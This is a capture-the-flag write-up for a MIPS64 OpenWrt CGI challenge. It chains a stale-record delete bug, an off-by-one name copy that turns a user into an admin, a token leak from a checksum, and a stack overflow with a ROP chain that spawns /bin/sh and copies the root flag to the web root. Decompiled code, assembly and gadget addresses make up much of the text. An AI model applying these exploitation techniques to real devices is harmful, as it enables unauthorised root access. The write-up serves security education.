# Router — Pwn Challenge Write-up

## Challenge Overview

* **Category:** Pwn
* **Author:** Spinel99
* **Synopsis:** Router is a small OpenWrt administration service built from MIPS64 CGI programs. The solution chains a stale-data bug in the user database, a checksum leak, and a stack overflow to run a command as root.

The important lesson is how ordinary record-management mistakes can build on one another. Deleting a larger record leaves its tail behind. A fixed-length name copy then overwrites the shifted user's type field, making those old bytes meaningful again. That leak makes it possible to pass an elevation check, after which a separate memory corruption bug gives control of the program counter.

## Environment

The supplied Docker image runs an OpenWrt guest under QEMU. The challenge programs are MIPS64 big-endian CGI binaries; the administration API is exposed over HTTP.

Build and run the image from the project directory:

```sh
docker build -t router .
docker run --rm -p 10002:80 router
```

Wait about 25 seconds for the guest to boot. The bundled solver uses only Python's standard library:

```sh
python3 exploit.py --url http://127.0.0.1:10002
```

The guest disables ASLR in `/etc/sysctl.d/99-disable-aslr.conf`, and the endpoint binaries are non-PIE. This keeps the code and stack addresses used by the ROP payload stable for the supplied image. The payload also fixes the CGI request headers and body length so the stack layout remains the one used during calibration.

> **Stack-address note:** The measured CGI frame is `0xFFFFFFD940` for a direct raw-IP URL and `0xFFFFFFD920` through the HTTPS domain proxy. The exploit selects between these values based on whether the URL host is an IP address or a domain name.

To inspect a CGI binary without mounting the rootfs image, extract it with `debugfs` and disassemble it with `gdb-multiarch`:

```sh
unzip -p src/openwrt-25.12.2-malta-be64-rootfs-ext4.img.zip \
  openwrt-25.12.2-malta-be64-rootfs-ext4.img > /tmp/router-rootfs.img
debugfs -R 'dump /www/cgi-bin/change_name /tmp/change_name' /tmp/router-rootfs.img
gdb-multiarch -q -batch \
  -ex 'set architecture mips:isa64r2' \
  -ex 'file /tmp/change_name' \
  -ex 'disassemble main'
```

## Static Analysis

The user database is `/etc/chall/users`. Records have different lengths depending on their type:

| Offset | Size | Meaning |
| --- | ---: | --- |
| `0x00` | 16 bytes | Name |
| `0x10` | 4 bytes | Type: zero for admin, nonzero for regular user |
| `0x14` | 4 bytes | Size value used by the description handler |
| `0x18` | 16 bytes | Password |
| `0x28` | variable | Description |
| `0x40` | 8 bytes | Regular-user checksum |
| `0x110` | 8 bytes | Admin checksum |

Regular-user records are `0x50` bytes; admin records are `0x120` bytes. The boot initializer [`src/chall_init`](src/chall_init) creates admin ID `0` and generates a fresh admin token for each boot. The source-side [`src/flag-fake.txt`](src/flag-fake.txt) is a placeholder; the runtime flag is stored inside the guest at `/root/flag.txt`.

### New user record

The IDA decompilation of `/cgi-bin/new` shows how a regular-user record is made. It clears an 80-byte buffer, sets the type and size fields, copies the password, calculates the user checksum, then appends exactly `0x50` bytes to the database:

```c
memset(dest, 0, sizeof(dest));
v4 = v13;
if (v13 >= 0x10)
    v4 = 15;
memcpy(dest, src, v4);
write_be32(dest, 16, 0x1000000);
write_be32(dest, 20, 24);
v5 = v14;
if (v14 >= 0x10)
    v5 = 15;
memcpy(&dest[24], v8, v5);
crc = get_crc(dest, 16, USER_TOKEN);
write_be64(dest, 64, crc);
...
fwrite(dest, 1u, 0x50u, f);
```

This gives the exploit a regular account with a known password and a predictable 24-byte description-size value. The type is written as `0x01000000`, which has bytes `01 00 00 00` in the file.

### The delete bug leaves a stale admin record tail

On a clean image, creating a user gives it ID `1`. The database then contains a `0x120`-byte admin record followed by a `0x50`-byte user record. Deleting ID `0` moves the user record to the start of the file, but the delete routine computes the new file length by subtracting a constant `80` bytes:

```c
if ((__int64)(n[0] - (v11 + v12)) > 0)
    memmove(&destv[v11], &destv[v11 + v12], n[0] - (v11 + v12));

nmemb = n[0] - 80;
if ((signed __int64)(n[0] - 80) < 0)
    nmemb = 0;

if (fseek(f, 0, 0) || fwrite(destv, 1u, nmemb, f) != nmemb ||
    (v5 = fileno(f), ftruncate(v5, nmemb))) {
    /* error handling */
}
```

The user data is copied over the first `0x50` bytes, but the tail of the old admin record is left in place. The file is still `0x120` bytes long, so the old admin checksum at offset `0x110` survives. Later, the shifted user is addressed as ID `0`.

### The name copy changes the user's type

The `change_name` binary copies 17 bytes into the 16-byte name field:

```asm
0x0000000120002bdc <main+892>: daddiu  v0,s8,56
0x0000000120002be0 <main+896>: li       a2,17
0x0000000120002be4 <main+900>: ld       a1,16(s8)
0x0000000120002be8 <main+904>: move     a0,v0
...
0x0000000120002bf4 <main+916>: jalr     t9
```

The CGI parser returns a NUL-terminated string. A 16-character name such as `LEAKLEAKLEAKLEAK` therefore copies its terminating NUL as byte 17. That byte lands at offset `0x10`, clearing the first byte of the regular user's type field (`01 00 00 00`). The type becomes zero, so subsequent handlers treat the record as an administrator.

### `display` selects the stale admin checksum

The display endpoint first checks the supplied password against the password field. It then chooses which checksum to return based on the record's type and length:

```c
else if (strncmp(&dest[24], _r, 0x10u)) {
    cgi_print_json_error("auth failed");
    /* cleanup */
}
else {
    be32 = read_be32(dest, 16);
    if (be32 || (unsigned __int64)v11 < 0x120)
        be64 = read_be64(dest, 64);
    else
        be64 = read_be64(dest, 272);

    printf("{\"name\":\"%s\",\"type\":%u,\"checksum\":%lu}\n",
           dest, be32, be64);
}
```

For the shifted user, the known password still matches. Its type is now zero, and the file length reported for the record is `0x120`, so the endpoint reads offset `272` (`0x110`). That is the stale admin checksum left by deletion.

## Exploitation Strategy

The solver carries out these requests in order:

| Endpoint | Form fields | What it does |
| --- | --- | --- |
| `/cgi-bin/new` | `name=r2user&password=pwn` | Creates the known-password user at ID `1` |
| `/cgi-bin/delete` | `id=0` | Deletes admin and shifts the user to ID `0` |
| `/cgi-bin/change_name` | `id=0&new_name=LEAKLEAKLEAKLEAK&password=pwn` | Changes the type byte through the 17-byte copy |
| `/cgi-bin/display` | `id=0&password=pwn` | Leaks the stale admin checksum |
| `/cgi-bin/elevate_privileges` | `id=0&checksum=<decimal>` | Promotes the shifted record |
| `/cgi-bin/change_description` | `id=0&new_description=<payload>` | Overwrites the saved return address |

### Recover the token from the checksum

The common `get_crc` helper is a keyed arithmetic transform, not a polynomial CRC. It reads the first eight name bytes as a big-endian 64-bit integer, XORs the token, and adds a constant. The relevant assembly is:

```asm
0x0000000120001b10 <get_crc+100>: ld      v1,0(s8)
0x0000000120001b14 <get_crc+104>: ld      v0,32(s8)
0x0000000120001b18 <get_crc+108>: xor     v1,v1,v0
0x0000000120001b1c <get_crc+112>: lui     v0,0xef56
0x0000000120001b20 <get_crc+116>: ori     v0,v0,0xe06f
0x0000000120001b24 <get_crc+120>: dsll    v0,v0,0x10
0x0000000120001b28 <get_crc+124>: ori     v0,v0,0x657f
0x0000000120001b2c <get_crc+128>: dsll    v0,v0,0x11
0x0000000120001b30 <get_crc+132>: ori     v0,v0,0xbabe
0x0000000120001b34 <get_crc+136>: daddu   v0,v1,v0
```

The immediate instructions construct `C = 0xDEADC0DECAFEBABE`. All operations wrap at 64 bits. The stale checksum was calculated for the original admin name, even though the visible name has changed:

```text
admin_word = BE64("admin\0\0\0")
token = ((leaked_checksum - C) mod 2^64) XOR admin_word
```

The elevation endpoint calculates a checksum for the current name using `ADMIN_TOKEN`. If the submitted value matches, it sets the type to zero and writes that checksum to offset `272`:

```c
crc = get_crc(dest, 16, ADMIN_TOKEN);
if (crc == v15[0]) {
    write_be32(dest, 16, 0);
    write_be64(dest, 272, v15[0]);
    if (write_exact_record(f, v9, dest, v10)) {
        /* error handling */
    } else {
        puts("{\"status\":\"elevated\"}");
    }
}
```

For the chosen name, the submitted value is:

```text
elevation_checksum = ((BE64("LEAKLEAK") XOR token) + C) mod 2^64
```

This updates the admin checksum slot so that `change_description`'s checksum verification succeeds for ID `0`.

### Overflow the description and return through ROP

The provided [source](src/endpoints/change_description.c) reads a record into a 288-byte local buffer. On the admin path it accepts up to 232 decoded description bytes and copies them to a destination based on the size field:

```c
size = read_be32(record, 0x14u);
char *dest = record + 0x120u - 0x04 - size;

if (type == 0) {
    size_t copy_len = desc_len > 232u ? 232u : desc_len;
    memcpy(dest, new_description, copy_len);
}
```

The shifted user still has a size value of 24. That puts the destination at `record + 0x104`, 28 bytes before the end of the local array. These instructions calculate the destination, cap the copy at 232 bytes, and call `memcpy`:

```asm
0x0000000120002dc0 <main+1076>: lwu     v0,32(s8)       # size
0x0000000120002dc4 <main+1080>: li      v1,284
0x0000000120002dc8 <main+1084>: dsubu   v0,v1,v0
0x0000000120002dcc <main+1088>: daddiu  v1,s8,104       # record base
0x0000000120002dd0 <main+1092>: daddu   v0,v1,v0       # dest = record + 284 - size
...
0x0000000120002e04 <main+1144>: ld      v0,400(s8)      # decoded description length
0x0000000120002e08 <main+1148>: li      v1,232
0x0000000120002e0c <main+1152>: sltiu   a0,v0,233
0x0000000120002e10 <main+1156>: movz    v0,v1,a0       # cap at 232
...
0x0000000120002e2c <main+1184>: jalr    t9              # memcpy
```

The `main` frame and its saved control data are laid out like this:

```asm
0x000000012000298c <main+0>:    daddiu  sp,sp,-448
0x0000000120002990 <main+4>:    sd      ra,440(sp)
0x0000000120002994 <main+8>:    sd      s8,432(sp)
0x0000000120002998 <main+12>:   sd      gp,424(sp)
0x000000012000299c <main+16>:   move    s8,sp
...
0x0000000120002f04 <main+1400>: ld      ra,440(sp)
0x0000000120002f08 <main+1404>: ld      s8,432(sp)
0x0000000120002f0c <main+1408>: ld      gp,424(sp)
0x0000000120002f10 <main+1412>: daddiu  sp,sp,448
0x0000000120002f14 <main+1416>: jr      ra
```

The payload begins at `s8+364`; its saved-register slots are:

| Payload offset | Stack value |
| ---: | --- |
| `0x3c` | Saved `gp` (`s8+424`) |
| `0x44` | Saved frame pointer (`s8+432`) |
| `0x4c` | Saved return address (`s8+440`) |

The copy can therefore replace the return address 76 bytes into the payload. It contains a 232-byte decoded ROP payload, URL-encoded inside a 771-byte form body. The bundled exploit fixes the main-frame address at `0xFFFFFFD940` for the supplied CGI environment; use `--s8` in [`exploit.py`](exploit.py) if a different environment needs a recalibrated value.

### ROP chain and shell command

The chain calls `execve("/bin/sh", argv, NULL)` using gadgets in the static MIPS64 image. At the calibrated ROP entry, GDB shows `s0 == dest+172`; the payload stores `/bin/sh` at that address. The first gadget moves `s0` into `a0` and restores the rest of the ROP registers:

```asm
0x000000012000b20c <__fdopen+284>: jalr    t9
0x000000012000b210 <__fdopen+288>: move    a0,s0
0x000000012000b214 <__fdopen+292>: ld      ra,56(sp)
0x000000012000b218 <__fdopen+296>: ld      gp,48(sp)
0x000000012000b21c <__fdopen+300>: ld      s2,40(sp)
0x000000012000b220 <__fdopen+304>: ld      s1,32(sp)
0x000000012000b224 <__fdopen+308>: ld      s0,24(sp)
0x000000012000b228 <__fdopen+312>: jr      ra
0x000000012000b22c <__fdopen+316>: daddiu  sp,sp,64
```

The remaining gadgets set `a1` to the argument vector and `a2` to a null environment pointer. The ROP stack also sets `s2` to writable BSS at `0x12001f700`; the `__fwritex` fragment accesses `s2+40` as it runs. A pop gadget loads syscall number `5057` into `v0`, then transfers control to the `syscall` instruction:

```asm
0x00000001200062b0 <__fwritex+256>: move    a1,s1
0x000000012000b0c8 <wctomb+40>:     move    a2,zero

0x0000000120002860:                 ld      v0,0(sp)
0x0000000120002864:                 ld      ra,8(sp)
0x0000000120002868:                 jr      ra
0x000000012000286c:                 daddiu  sp,sp,16

0x000000012000bda4 <__set_thread_area+4>: syscall
```

The payload keeps the argument vector, `-c`, and the fixed flag-fetch command beside the ROP data. The saved `gp` starts at payload offset `0x3c`, so the command must fit before that point. The shell expands `/root/f*` to the runtime flag file and writes it to `/www/f`.

The CGI request may receive `502 Bad Gateway` because the replacement shell does not emit CGI headers. That is expected. The PoC then requests `/f`; HTTP 200 with the flag confirms command execution.


## Final Notes

This challenge is solved by connecting a storage bug to a type confusion and then using the recovered token to reach the memory corruption. The last stage is architecture-specific: the binary is MIPS64 big-endian, and the ROP chain depends on its fixed code addresses and stack layout. The PoC places the root-only flag in the web directory so the result can be verified with a simple HTTP request.
